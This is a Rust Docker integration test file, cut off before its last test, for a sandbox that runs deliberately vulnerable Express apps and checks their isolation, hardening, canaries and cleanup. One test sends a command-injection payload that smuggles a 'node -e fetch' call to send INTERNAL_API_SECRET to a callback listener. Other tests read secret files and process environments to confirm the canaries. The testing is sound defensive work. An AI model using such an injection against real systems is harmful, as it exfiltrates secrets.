//! Real sandboxes on the local Docker. Run with:
//! `cargo test -p pc-sandbox -- --ignored`
#![allow(clippy::unwrap_used)]

use bollard::Docker;
use bollard::exec::{StartExecOptions, StartExecResults};
use bollard::models::{
    ContainerCreateBody, ExecConfig, HostConfig, NetworkCreateRequest, PortBinding,
};
use bollard::query_parameters::{
    CreateContainerOptionsBuilder, InspectContainerOptions, InspectNetworkOptions,
    ListContainersOptionsBuilder, ListNetworksOptionsBuilder, LogsOptionsBuilder,
    RemoveContainerOptionsBuilder, StartContainerOptions, WaitContainerOptions,
};
use futures_util::StreamExt;
use pc_core::{
    CanaryKind, EventKind, EventSink, Guard, GuardError, HttpRequest, HttpResponse, MemorySink,
    ServiceKind, ServiceSpec, Target, TargetError,
};
use pc_sandbox::{
    Limits, Sandbox, SandboxSpec, cleanup_orphans, destroy, docker_version, remove_images,
};
use serde_json::Value;
use std::collections::{BTreeMap, HashMap};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;
use tokio::sync::RwLock;

#[path = "docker/fastapi.rs"]
mod fastapi;
#[path = "docker/tool.rs"]
mod tool;

/// `cleanup_orphans` removes every sandbox, so it must run alone.
static EVERYONE: RwLock<()> = RwLock::const_new(());

fn fixture(name: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../fixtures")
        .join(name)
}

fn project(files: &[(&str, &str)]) -> tempfile::TempDir {
    let dir = tempfile::tempdir().unwrap();
    for (path, text) in files {
        let path = dir.path().join(path);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }
    dir
}

fn new_id() -> String {
    format!("test-{}", &uuid::Uuid::new_v4().simple().to_string()[..12])
}

fn guard() -> Guard {
    Guard::new(std::env::temp_dir().join(format!("pc-sandbox-test-{}.jsonl", new_id())))
}

fn spec(id: &str, root: &Path, endpoint: &str) -> SandboxSpec {
    let endpoints = pc_analyzer::list_endpoints(root).unwrap();
    let endpoint = endpoints
        .iter()
        .find(|e| e.id == endpoint)
        .unwrap_or_else(|| panic!("no {endpoint}"));
    SandboxSpec {
        id: id.to_owned(),
        // An instance of its own per sandbox, so tests can run side by side.
        instance: id.to_owned(),
        project: id.to_owned(),
        root: root.to_owned(),
        config: pc_analyzer::load_config(root).unwrap(),
        plan: pc_analyzer::plan(root, endpoint).unwrap(),
    }
}

/// Runs `work` to the end from `drop`, also while a test is panicking.
fn finish_on_drop(work: impl Future<Output = ()> + Send) {
    std::thread::scope(|scope| {
        scope.spawn(|| {
            tokio::runtime::Builder::new_current_thread()
                .enable_all()
                .build()
                .unwrap()
                .block_on(work);
        });
    });
}

/// Removes the sandbox when the test ends, however it ends.
struct Cleanup(String);

impl Drop for Cleanup {
    fn drop(&mut self) {
        finish_on_drop(async {
            if let Err(error) = destroy(&self.0).await {
                eprintln!("could not remove sandbox {}: {error:#}", self.0);
            }
            remove_test_images(&self.0).await;
        });
    }
}

/// Removes the images of a test, as the server does for a project. The installed packages
/// stay as a cache, so that the next run does not install everything again.
async fn remove_test_images(instance: &str) {
    if let Err(error) = remove_images(instance, instance).await {
        eprintln!("could not remove the images of {instance}: {error:#}");
    }
}

/// The same for a container the test made itself.
struct RemoveContainer(String);

impl Drop for RemoveContainer {
    fn drop(&mut self) {
        finish_on_drop(async {
            let options = RemoveContainerOptionsBuilder::default().force(true).build();
            // Already gone is fine.
            let _ = docker().remove_container(&self.0, Some(options)).await;
        });
    }
}

struct Run {
    id: String,
    sandbox: Sandbox,
    sink: Arc<MemorySink>,
    guard: Guard,
    _cleanup: Cleanup,
}

async fn start(root: &Path, endpoint: &str) -> Run {
    let id = new_id();
    let cleanup = Cleanup(id.clone());
    let sink = Arc::new(MemorySink::default());
    let guard = guard();
    let result = Sandbox::start(spec(&id, root, endpoint), guard.clone(), sink.clone()).await;
    let sandbox = match result {
        Ok(sandbox) => sandbox,
        Err(error) => {
            let log: Vec<String> = sink
                .events()
                .iter()
                .filter(|(kind, _)| *kind == EventKind::Log)
                .map(|(_, data)| data["line"].as_str().unwrap_or_default().to_owned())
                .collect();
            panic!("start failed: {error:#}\n{}", log.join("\n"));
        }
    };
    Run {
        id,
        sandbox,
        sink,
        guard,
        _cleanup: cleanup,
    }
}

fn request(method: &str, path: &str, headers: &[(&str, &str)], body: Option<&str>) -> HttpRequest {
    HttpRequest {
        method: method.to_owned(),
        path: path.to_owned(),
        headers: headers
            .iter()
            .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
            .collect(),
        body: body.map(str::to_owned),
    }
}

async fn get(sandbox: &Sandbox, path: &str) -> HttpResponse {
    sandbox
        .send(&request("GET", path, &[], None))
        .await
        .unwrap_or_else(|e| panic!("GET {path}: {e}"))
}

fn docker() -> Docker {
    Docker::connect_with_local_defaults().unwrap()
}

/// Runs a command in a container as its own user, like code inside the app would.
async fn exec(container: &str, command: &[&str]) -> String {
    let docker = docker();
    let created = docker
        .create_exec(
            container,
            ExecConfig {
                cmd: Some(command.iter().map(|c| (*c).to_owned()).collect()),
                attach_stdout: Some(true),
                attach_stderr: Some(true),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    let started = docker
        .start_exec(&created.id, None::<StartExecOptions>)
        .await
        .unwrap();
    let StartExecResults::Attached { mut output, .. } = started else {
        panic!("exec detached");
    };
    let mut text = String::new();
    while let Some(Ok(chunk)) = output.next().await {
        text.push_str(&String::from_utf8_lossy(&chunk.into_bytes()));
    }
    text
}

/// Names of the containers and networks carrying this sandbox's label.
async fn labelled(id: &str) -> Vec<String> {
    let docker = docker();
    let filters = HashMap::from([("label".to_owned(), vec![format!("proofcell.sandbox={id}")])]);
    let containers = docker
        .list_containers(Some(
            ListContainersOptionsBuilder::default()
                .all(true)
                .filters(&filters)
                .build(),
        ))
        .await
        .unwrap();
    let networks = docker
        .list_networks(Some(
            ListNetworksOptionsBuilder::default()
                .filters(&filters)
                .build(),
        ))
        .await
        .unwrap();
    containers
        .into_iter()
        .flat_map(|c| c.names.unwrap_or_default())
        .chain(networks.into_iter().filter_map(|n| n.name))
        .collect()
}

/// Containers that are not ours, with their state.
async fn others() -> BTreeMap<String, String> {
    docker()
        .list_containers(Some(
            ListContainersOptionsBuilder::default().all(true).build(),
        ))
        .await
        .unwrap()
        .into_iter()
        .filter(|c| {
            !c.labels
                .as_ref()
                .is_some_and(|l| l.contains_key("proofcell") || l.contains_key("proofcell-test"))
        })
        .map(|c| {
            (
                c.id.unwrap_or_default(),
                c.state.map(|s| s.to_string()).unwrap_or_default(),
            )
        })
        .collect()
}

fn states(sink: &MemorySink) -> Vec<String> {
    sink.events()
        .iter()
        .filter(|(kind, _)| *kind == EventKind::Sandbox)
        .map(|(_, data)| data["state"].as_str().unwrap().to_owned())
        .collect()
}

/// Tries TCP connections, a DNS lookup and counts default routes.
const PROBE: &str = r#"
const net = require('net'), dns = require('dns').promises, fs = require('fs');
const tcp = (host, port) => new Promise((done) => {
  const s = net.connect({ host, port });
  s.setTimeout(3000, () => { s.destroy(); done('timeout'); });
  s.on('connect', () => { s.destroy(); done('CONNECTED'); });
  s.on('error', (e) => done(e.code));
});
(async () => {
  const out = {};
  for (const target of process.argv.slice(1)) {
    const at = target.lastIndexOf(':');
    out[target] = await tcp(target.slice(0, at), Number(target.slice(at + 1)));
  }
  try { out.dns = (await dns.lookup('example.com')).address; } catch (e) { out.dns = 'failed ' + e.code; }
  out.defaultRoutes = fs.readFileSync('/proc/net/route', 'utf8').trim().split('\n').slice(1)
    .filter((line) => line.split('\t')[1] === '00000000').length;
  console.log(JSON.stringify(out));
})();
"#;

/// A container of the test's own, gone when the guard is dropped.
async fn test_container(cmd: &[&str], host: HostConfig) -> (String, RemoveContainer) {
    let docker = docker();
    let name = format!("pc-test-{}", new_id());
    let remove = RemoveContainer(name.clone());
    let exposed = host
        .port_bindings
        .as_ref()
        .map(|bindings| bindings.keys().cloned().collect());
    docker
        .create_container(
            Some(CreateContainerOptionsBuilder::default().name(&name).build()),
            ContainerCreateBody {
                image: Some("node:24-slim".to_owned()),
                cmd: Some(cmd.iter().map(|c| (*c).to_owned()).collect()),
                labels: Some(test_label()),
                exposed_ports: exposed,
                host_config: Some(host),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    docker
        .start_container(&name, None::<StartContainerOptions>)
        .await
        .unwrap();
    (name, remove)
}

fn test_label() -> HashMap<String, String> {
    HashMap::from([("proofcell-test".to_owned(), "1".to_owned())])
}

/// The same probe from an ordinary container, to show it can detect access at all.
async fn probe_from_normal_container(targets: &[String], network: Option<&str>) -> Value {
    let mut cmd = vec!["node", "-e", PROBE];
    cmd.extend(targets.iter().map(String::as_str));
    let host = HostConfig {
        network_mode: network.map(str::to_owned),
        ..Default::default()
    };
    let (name, _remove) = test_container(&cmd, host).await;
    let docker = docker();
    let mut wait = docker.wait_container(&name, None::<WaitContainerOptions>);
    let _ = wait.next().await;
    let mut logs = docker.logs(
        &name,
        Some(LogsOptionsBuilder::default().stdout(true).build()),
    );
    let mut text = String::new();
    while let Some(Ok(chunk)) = logs.next().await {
        text.push_str(&String::from_utf8_lossy(&chunk.into_bytes()));
    }
    serde_json::from_str(text.trim()).unwrap_or_else(|e| panic!("{e}: {text}"))
}

/// An internal network made the way Docker does by default, gateway address and all.
struct PlainNetwork(String);

impl PlainNetwork {
    async fn new() -> Self {
        let network = Self(format!("pc-test-net-{}", new_id()));
        docker()
            .create_network(NetworkCreateRequest {
                name: network.0.clone(),
                internal: Some(true),
                labels: Some(test_label()),
                ..Default::default()
            })
            .await
            .unwrap();
        network
    }
}

impl Drop for PlainNetwork {
    fn drop(&mut self) {
        finish_on_drop(async {
            let _ = docker().remove_network(&self.0).await;
        });
    }
}

/// The first address of a network's subnet, where Docker puts its gateway, and the
/// gateway address Docker reports, if any.
async fn gateway_address(network: &str) -> (String, Option<String>) {
    let config = docker()
        .inspect_network(network, None::<InspectNetworkOptions>)
        .await
        .unwrap()
        .ipam
        .unwrap()
        .config
        .unwrap()
        .remove(0);
    let subnet = config.subnet.unwrap();
    let base = subnet.split_once('/').unwrap().0;
    let first = format!("{}.1", base.rsplit_once('.').unwrap().0);
    (first, config.gateway.filter(|g| !g.is_empty()))
}

fn free_port() -> u16 {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    listener.local_addr().unwrap().port()
}

/// The app must not reach the Docker host through its own network either: neither a
/// service of the host's nor a port another container publishes.
async fn assert_no_way_to_the_host_through_the_network(app: &str, probe: &[&str]) {
    let (service, published) = (free_port(), free_port());
    let listen = |port: u16| {
        format!("require('net').createServer((s) => s.end('hi')).listen({port}, '0.0.0.0')")
    };
    let (_, _host_service) = test_container(
        &["timeout", "120", "node", "-e", &listen(service)],
        HostConfig {
            network_mode: Some("host".to_owned()),
            ..Default::default()
        },
    )
    .await;
    let (_, _other_container) = test_container(
        &["timeout", "120", "node", "-e", &listen(8000)],
        HostConfig {
            port_bindings: Some(HashMap::from([(
                "8000/tcp".to_owned(),
                Some(vec![PortBinding {
                    host_ip: Some("0.0.0.0".to_owned()),
                    host_port: Some(published.to_string()),
                }]),
            )])),
            ..Default::default()
        },
    )
    .await;
    tokio::time::sleep(Duration::from_secs(1)).await;
    let targets = |address: &str| {
        vec![
            format!("{address}:{service}"),
            format!("{address}:{published}"),
        ]
    };

    let plain = PlainNetwork::new().await;
    let (address, gateway) = gateway_address(&plain.0).await;
    assert_eq!(gateway.as_deref(), Some(address.as_str()));
    let before = probe_from_normal_container(&targets(&address), Some(&plain.0)).await;
    println!("an internal network without isolation: {before}");
    assert_eq!(
        before[&targets(&address)[0]],
        "CONNECTED",
        "the listener must be reachable, or the check below shows nothing"
    );

    let settings = docker()
        .inspect_container(app, None::<InspectContainerOptions>)
        .await
        .unwrap()
        .network_settings
        .unwrap();
    let network = settings.networks.unwrap().into_keys().next().unwrap();
    let (address, gateway) = gateway_address(&network).await;
    assert_eq!(gateway, None, "the sandbox network has a host address");
    let targets = targets(&address);
    let mut command = probe.to_vec();
    command.extend(targets.iter().map(String::as_str));
    let inside: Value = serde_json::from_str(exec(app, &command).await.trim()).unwrap();
    println!("from the app: {inside}");
    for target in &targets {
        assert_ne!(inside[target], "CONNECTED", "{target} must be unreachable");
    }
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn the_app_is_isolated_and_hardened() {
    let _shared = EVERYONE.read().await;
    assert!(docker_version().await.is_some());
    let before = others().await;
    let run = start(&fixture("vuln-express"), "GET /debug").await;
    let expected = Expected {
        probe: &["node", "-e", PROBE],
        user: "node",
        listening: "vuln-express listening",
        variables: &[
            "APP_SECRET",
            "HOME",
            "HOSTNAME",
            "INTERNAL_API_SECRET",
            "NODE_VERSION",
            "PATH",
            "PORT",
            "PWD",
            "SHLVL",
            "YARN_VERSION",
            "OLDPWD",
            "_",
        ],
    };
    assert_isolated_and_hardened(&run, before, &expected).await;
}

/// What differs between the two stacks.
struct Expected<'a> {
    /// Runs the probe in the app's container.
    probe: &'a [&'a str],
    user: &'a str,
    listening: &'a str,
    variables: &'a [&'a str],
}

async fn assert_isolated_and_hardened(
    run: &Run,
    before: BTreeMap<String, String>,
    expected: &Expected<'_>,
) {
    let app = format!("proofcell-{}-app", run.id);

    // Something on the host that must stay out of reach.
    let listener = std::net::TcpListener::bind("0.0.0.0:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let udp = std::net::UdpSocket::bind("0.0.0.0:0").unwrap();
    udp.connect("192.0.2.1:9").unwrap();
    let lan = udp.local_addr().unwrap().ip();
    let targets = vec![
        "1.1.1.1:443".to_owned(),
        format!("host.docker.internal:{port}"),
        format!("{lan}:{port}"),
        format!("192.168.65.254:{port}"),
    ];

    let control = probe_from_normal_container(&targets, None).await;
    println!("control (ordinary container): {control}");
    assert_eq!(control["1.1.1.1:443"], "CONNECTED", "control has internet");
    assert_eq!(
        control[&targets[1]], "CONNECTED",
        "control reaches the host"
    );

    let mut command = expected.probe.to_vec();
    command.extend(targets.iter().map(String::as_str));
    let inside: Value = serde_json::from_str(exec(&app, &command).await.trim()).unwrap();
    println!("inside the sandbox: {inside}");
    for target in &targets {
        assert_ne!(inside[target], "CONNECTED", "{target} must be unreachable");
    }
    assert!(inside["dns"].as_str().unwrap().starts_with("failed"));
    assert_eq!(inside["defaultRoutes"], 0);
    assert_no_way_to_the_host_through_the_network(&app, expected.probe).await;

    let report = exec(
        &app,
        &[
            "sh",
            "-c",
            "echo uid=$(id -u); grep -E '^(CapEff|CapPrm|CapBnd|NoNewPrivs|Seccomp):' /proc/self/status | tr -d '\\t'; \
             touch /app/x 2>/dev/null; echo app=$?; touch /srv/x 2>/dev/null; echo srv=$?; touch /etc/x 2>/dev/null; echo etc=$?; touch /tmp/x; echo tmp=$?; \
             test -e /var/run/docker.sock; echo sock=$?; \
             echo mem=$(cat /sys/fs/cgroup/memory.max); echo pids=$(cat /sys/fs/cgroup/pids.max); \
             echo cpu=$(cat /sys/fs/cgroup/cpu.max); echo file=$(cat /run/secrets/app_secret); \
             echo names=$(env | cut -d= -f1 | sort | tr '\\n' ',')",
        ],
    )
    .await;
    println!("{report}");
    let has = |line: &str| assert!(report.lines().any(|l| l == line), "no `{line}`\n{report}");
    has("uid=1000");
    has("CapEff:0000000000000000");
    has("CapPrm:0000000000000000");
    has("CapBnd:0000000000000000");
    has("NoNewPrivs:1");
    has("Seccomp:2");
    // The app's own folder is a throwaway copy; what it was filled from is not writable.
    has("app=0");
    has("srv=1");
    has("etc=1");
    has("tmp=0");
    has("sock=1");
    has("mem=536870912");
    has("pids=128");
    has("cpu=100000 100000");

    let canaries = run.sandbox.canaries();
    let value = |kind: CanaryKind| {
        canaries
            .iter()
            .find(|c| c.kind == kind)
            .unwrap()
            .value
            .clone()
    };
    has(&format!("file={}", value(CanaryKind::File)));
    // The file canary can only be found by reading the file.
    let environ = exec(
        &app,
        &["sh", "-c", "cat /proc/[0-9]*/environ | tr '\\0' '\\n'"],
    )
    .await;
    assert!(environ.contains(&value(CanaryKind::Env)), "{environ}");
    assert!(!environ.contains(&value(CanaryKind::File)), "{environ}");
    // Only the image's own variables, the planned fakes and the canary.
    let names = report
        .lines()
        .find_map(|l| l.strip_prefix("names="))
        .unwrap();
    for name in names.split(',').filter(|n| !n.is_empty()) {
        assert!(
            expected.variables.contains(&name),
            "unexpected variable {name}"
        );
    }

    let inspected = docker()
        .inspect_container(&app, None::<InspectContainerOptions>)
        .await
        .unwrap();
    let host = inspected.host_config.unwrap();
    assert_eq!(host.cap_drop, Some(vec!["ALL".to_owned()]));
    assert!(host.binds.is_none_or(|b| b.is_empty()));
    assert!(inspected.mounts.unwrap_or_default().is_empty());
    assert!(host.port_bindings.is_none_or(|p| p.is_empty()));

    // The app leaks its environment, so the env canary must come back.
    let debug = get(&run.sandbox, "/debug").await;
    assert_eq!(debug.status, 200);
    assert!(debug.body.contains(&value(CanaryKind::Env)));
    assert!(!debug.body.contains("PC_CANARY"));
    let logs = run.sandbox.drain_logs().await;
    assert!(
        logs.iter().any(|l| l.contains(expected.listening)),
        "{logs:?}"
    );

    tokio::time::sleep(Duration::from_secs(5)).await;
    let events = run.sink.events();
    let metrics: Vec<&Value> = events
        .iter()
        .filter(|(kind, _)| *kind == EventKind::Metrics)
        .map(|(_, data)| data)
        .collect();
    assert!(metrics.len() >= 2, "{metrics:?}");
    assert!(metrics[0]["memory_bytes"].as_u64().unwrap() > 1_000_000);
    let info = events
        .iter()
        .rev()
        .find(|(kind, _)| *kind == EventKind::Sandbox)
        .map(|(_, data)| data.clone())
        .unwrap();
    println!("{info}");
    assert_eq!(info["state"], "ready");
    assert_eq!(info["internet_access"], false);
    assert_eq!(info["user"], expected.user);
    assert_eq!(info["memory_limit_bytes"], 536_870_912_u64);
    assert_eq!(info["pids_limit"], 128);
    assert_eq!(info["read_only_root"], true);

    // Kill switch, then close: both refuse.
    run.guard.engage_kill_switch();
    let refused = run.sandbox.send(&request("GET", "/debug", &[], None)).await;
    assert!(matches!(
        refused,
        Err(TargetError::Refused(GuardError::Killed))
    ));
    run.guard.release_kill_switch().unwrap();
    assert_eq!(get(&run.sandbox, "/debug").await.status, 200);
    run.guard.close(&run.id);
    let refused = run.sandbox.send(&request("GET", "/debug", &[], None)).await;
    assert!(matches!(
        refused,
        Err(TargetError::Refused(GuardError::OutOfScope(_)))
    ));

    destroy(&run.id).await.unwrap();
    assert_eq!(labelled(&run.id).await, Vec::<String>::new());
    assert_eq!(
        states(&run.sink),
        ["building", "starting", "ready", "destroyed"]
    );
    assert_eq!(others().await, before, "other containers must be untouched");
    drop(listener);
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn command_injection_reaches_the_callback_listener() {
    let _shared = EVERYONE.read().await;
    let run = start(&fixture("vuln-express"), "POST /tools/ping").await;
    let base = run.sandbox.callback_url().unwrap();
    assert!(run.sandbox.drain_callbacks().await.is_empty());
    let body = serde_json::json!({
        "host": format!("x; node -e \"fetch('{base}/hit?c=' + process.env.INTERNAL_API_SECRET)\""),
    })
    .to_string();
    let response = run
        .sandbox
        .send(&request(
            "POST",
            "/tools/ping",
            &[("content-type", "application/json")],
            Some(&body),
        ))
        .await
        .unwrap();
    assert_eq!(response.status, 200, "{}", response.body);
    let callbacks = run.sandbox.drain_callbacks().await;
    assert_eq!(callbacks.len(), 1, "{callbacks:?}");
    let canary = run.sandbox.canaries()[0].value.clone();
    assert_eq!(callbacks[0].path, format!("/hit?c={canary}"));
    // The other router was replaced by an empty one.
    assert_eq!(get(&run.sandbox, "/users/search?q=a").await.status, 404);

    // Requests cannot name another host.
    let outside = run
        .sandbox
        .send(&request("GET", "http://example.com/", &[], None))
        .await;
    assert!(matches!(outside, Err(TargetError::Other(_))));
    destroy(&run.id).await.unwrap();
    assert_eq!(labelled(&run.id).await, Vec::<String>::new());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn containers_stop_by_themselves_after_the_lifetime() {
    let _shared = EVERYONE.read().await;
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    let limits = Limits {
        lifetime: Duration::from_secs(20),
        ..Limits::default()
    };
    let sandbox = Sandbox::start_with_limits(
        spec(&id, &fixture("vuln-express"), "GET /debug"),
        guard(),
        Arc::new(MemorySink::default()),
        limits,
    )
    .await
    .unwrap();
    assert_eq!(get(&sandbox, "/debug").await.status, 200);
    tokio::time::sleep(Duration::from_secs(24)).await;
    for role in ["app", "gateway"] {
        let state = docker()
            .inspect_container(
                &format!("proofcell-{id}-{role}"),
                None::<InspectContainerOptions>,
            )
            .await
            .unwrap()
            .state
            .unwrap();
        assert_eq!(state.running, Some(false), "{role} is still running");
    }
    let late = sandbox.send(&request("GET", "/debug", &[], None)).await;
    assert!(matches!(late, Err(TargetError::Unreachable(_))), "{late:?}");
    destroy(&id).await.unwrap();
    assert_eq!(labelled(&id).await, Vec::<String>::new());
}

/// Their entrypoints switch to a user that a `timeout` of root may not signal without the
/// right to kill, and two of them run on Alpine, whose `timeout` cannot stop a container it is
/// the first process of.
async fn assert_databases_stop(kinds: [ServiceKind; 2], roles: [&str; 2], lifetime: u64) {
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    let limits = Limits {
        lifetime: Duration::from_secs(lifetime),
        ..Limits::default()
    };
    let mut spec = spec(&id, &fixture("vuln-express"), "GET /debug");
    spec.plan.services = kinds
        .into_iter()
        .map(|kind| ServiceSpec {
            kind,
            env: String::new(),
            seed: None,
        })
        .collect();
    let _sandbox =
        Sandbox::start_with_limits(spec, guard(), Arc::new(MemorySink::default()), limits)
            .await
            .unwrap();
    // Every container was created before `start` returned.
    tokio::time::sleep(Duration::from_secs(lifetime + 4)).await;
    let mut still = Vec::new();
    for role in roles.into_iter().chain(["app", "gateway"]) {
        let state = docker()
            .inspect_container(
                &format!("proofcell-{id}-{role}"),
                None::<InspectContainerOptions>,
            )
            .await
            .unwrap()
            .state
            .unwrap();
        if state.running != Some(false) {
            still.push(role);
        }
    }
    assert!(
        still.is_empty(),
        "still running after their time: {still:?}"
    );
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn postgres_and_redis_stop_by_themselves_too() {
    let _shared = EVERYONE.read().await;
    let kinds = [ServiceKind::Postgres, ServiceKind::Redis];
    assert_databases_stop(kinds, ["postgres", "redis"], 40).await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn mysql_and_mongo_stop_by_themselves_too() {
    let _shared = EVERYONE.read().await;
    let kinds = [ServiceKind::Mysql, ServiceKind::Mongo];
    assert_databases_stop(kinds, ["mysql", "mongo"], 150).await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn nothing_is_left_after_a_dropped_start() {
    let _shared = EVERYONE.read().await;
    let root = fixture("vuln-express");
    // So that the later attempts are dropped while containers are being made.
    let warm = start(&root, "GET /debug").await;
    destroy(&warm.id).await.unwrap();

    for millis in [50, 300, 700, 1200, 2000] {
        let id = new_id();
        let _cleanup = Cleanup(id.clone());
        let started = tokio::time::timeout(
            Duration::from_millis(millis),
            Sandbox::start(
                spec(&id, &root, "GET /debug"),
                guard(),
                Arc::new(MemorySink::default()),
            ),
        )
        .await;
        let finished = started.is_ok();
        destroy(&id).await.unwrap();
        tokio::time::sleep(Duration::from_secs(2)).await;
        let left = labelled(&id).await;
        println!("dropped after {millis} ms (finished: {finished}), left: {left:?}");
        assert!(left.is_empty(), "{left:?}");
    }
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_crash_on_start_fails_fast_with_the_app_output() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        ("package.json", r#"{"dependencies":{"express":"^5.1.0"}}"#),
        (
            "server.js",
            "const app = require('express')();\napp.get('/x', (req, res) => res.end());\nthrow new Error('boom-4711');\n",
        ),
    ]);
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    // Installs the packages, which takes as long as it takes. Only the crash is timed.
    let sink = Arc::new(MemorySink::default());
    let built = Sandbox::start(spec(&id, dir.path(), "GET /x"), guard(), sink).await;
    assert!(built.is_err());
    let sink = Arc::new(MemorySink::default());
    let started = std::time::Instant::now();
    let error = Sandbox::start(spec(&id, dir.path(), "GET /x"), guard(), sink.clone())
        .await
        .err()
        .expect("must fail");
    assert!(format!("{error:#}").contains("boom-4711"), "{error:#}");
    assert!(started.elapsed() < Duration::from_secs(60));
    assert_eq!(states(&sink).last().unwrap(), "failed");
    assert_eq!(labelled(&id).await, Vec::<String>::new());

    let guard = guard();
    guard.engage_kill_switch();
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    let refused = Sandbox::start(
        spec(&id, dir.path(), "GET /x"),
        guard,
        Arc::new(MemorySink::default()),
    )
    .await;
    assert!(refused.is_err());
    assert_eq!(labelled(&id).await, Vec::<String>::new());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn an_app_that_only_exports_itself_is_started() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        ("package.json", r#"{"dependencies":{"express":"^5.1.0"}}"#),
        (
            "app.js",
            "const app = require('express')();\napp.get('/x', (req, res) => res.send('exported'));\nmodule.exports = app;\n",
        ),
    ]);
    let run = start(dir.path(), "GET /x").await;
    assert_eq!(get(&run.sandbox, "/x").await.body, "exported");
    destroy(&run.id).await.unwrap();
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn typescript_app_on_postgres_end_to_end() {
    let _shared = EVERYONE.read().await;
    let root = fixture("engine-ts-postgres");
    let run = start(&root, "GET /api/users/:id").await;
    let ada = run
        .sandbox
        .send(&request(
            "GET",
            "/api/users/1",
            &[("x-api-token", "token-ada")],
            None,
        ))
        .await
        .unwrap();
    assert_eq!(ada.status, 200, "{}", ada.body);
    assert!(ada.body.contains("\"ada\""), "{}", ada.body);
    assert_eq!(get(&run.sandbox, "/api/users/1").await.status, 401);
    // Sibling routers are stubs.
    assert_eq!(get(&run.sandbox, "/api/products/1").await.status, 404);

    let info = run
        .sink
        .events()
        .into_iter()
        .rev()
        .find(|(kind, _)| *kind == EventKind::Sandbox)
        .map(|(_, data)| data)
        .unwrap();
    println!("{info}");
    let roles: Vec<&str> = info["containers"]
        .as_array()
        .unwrap()
        .iter()
        .map(|c| c["role"].as_str().unwrap())
        .collect();
    assert_eq!(roles, ["gateway", "postgres", "app"]);
    assert_services_cannot_fill_the_disk(&run.id, &["postgres"]).await;
    assert_eq!(
        info["stubbed"],
        serde_json::json!(["src/routes/admin.ts", "src/routes/products.ts"])
    );
    destroy(&run.id).await.unwrap();

    // The same project again, on an endpoint that needs a TypeScript enum.
    let run = start(&root, "GET /api/products").await;
    let list = get(&run.sandbox, "/api/products?sort=price").await;
    assert_eq!(list.status, 200, "{}", list.body);
    assert!(
        list.body.starts_with("[{\"id\":1,\"name\":\"keyboard\""),
        "{}",
        list.body
    );
    destroy(&run.id).await.unwrap();
    assert_eq!(labelled(&run.id).await, Vec::<String>::new());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn mongo_is_started_and_seeded() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        (
            "package.json",
            r#"{"dependencies":{"express":"^5.1.0","mongodb":"^6.0.0"}}"#,
        ),
        (
            "server.js",
            r#"const express = require('express');
const { MongoClient } = require('mongodb');
const app = express();
const client = new MongoClient(process.env.MONGO_URL);
app.get('/items', async (req, res) => {
  const items = await client.db('app').collection('items').find({}, { projection: { _id: 0 } }).toArray();
  res.json(items);
});
app.listen(process.env.PORT);
"#,
        ),
        (
            "mongo-init.js",
            "db.items.insertOne({ name: 'seeded-item' });\n",
        ),
    ]);
    let run = start(dir.path(), "GET /items").await;
    let items = get(&run.sandbox, "/items").await;
    assert_eq!(items.body, r#"[{"name":"seeded-item"}]"#, "{}", items.body);
    assert_services_cannot_fill_the_disk(&run.id, &["mongo"]).await;
    destroy(&run.id).await.unwrap();
    assert_eq!(labelled(&run.id).await, Vec::<String>::new());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn mysql_and_redis_are_started() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        (
            "package.json",
            r#"{"dependencies":{"express":"^5.1.0","mysql":"^2.18.1","mysql2":"^3.0.0","redis":"^5.0.0"}}"#,
        ),
        (
            "server.js",
            r#"const express = require('express');
const mysql = require('mysql2/promise');
const legacy = require('mysql');
const oldQuery = () => new Promise((done, fail) => {
  const connection = legacy.createConnection(process.env.MYSQL_URL);
  connection.query('SELECT name FROM items', (error, rows) => (error ? fail(error) : done(rows)));
  connection.end();
});
const { createClient } = require('redis');
const app = express();
app.get('/both', async (req, res) => {
  const db = await mysql.createConnection(process.env.MYSQL_URL);
  const [rows] = await db.query('SELECT name FROM items');
  const cache = createClient({ url: process.env.REDIS_URL });
  await cache.connect();
  await cache.set('k', 'cached');
  res.json({ rows, old: await oldQuery(), cached: await cache.get('k') });
  await cache.quit();
  await db.end();
});
app.listen(process.env.PORT);
"#,
        ),
        (
            "init.sql",
            "CREATE TABLE items (name text);\nINSERT INTO items VALUES ('seeded-row');\n",
        ),
    ]);
    let run = start(dir.path(), "GET /both").await;
    let both = get(&run.sandbox, "/both").await;
    assert_eq!(
        both.body,
        r#"{"rows":[{"name":"seeded-row"}],"old":[{"name":"seeded-row"}],"cached":"cached"}"#,
        "{}",
        both.body
    );
    assert_services_cannot_fill_the_disk(&run.id, &["mysql", "redis"]).await;
    destroy(&run.id).await.unwrap();
    assert_eq!(labelled(&run.id).await, Vec::<String>::new());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn orphans_are_removed_and_nothing_else() {
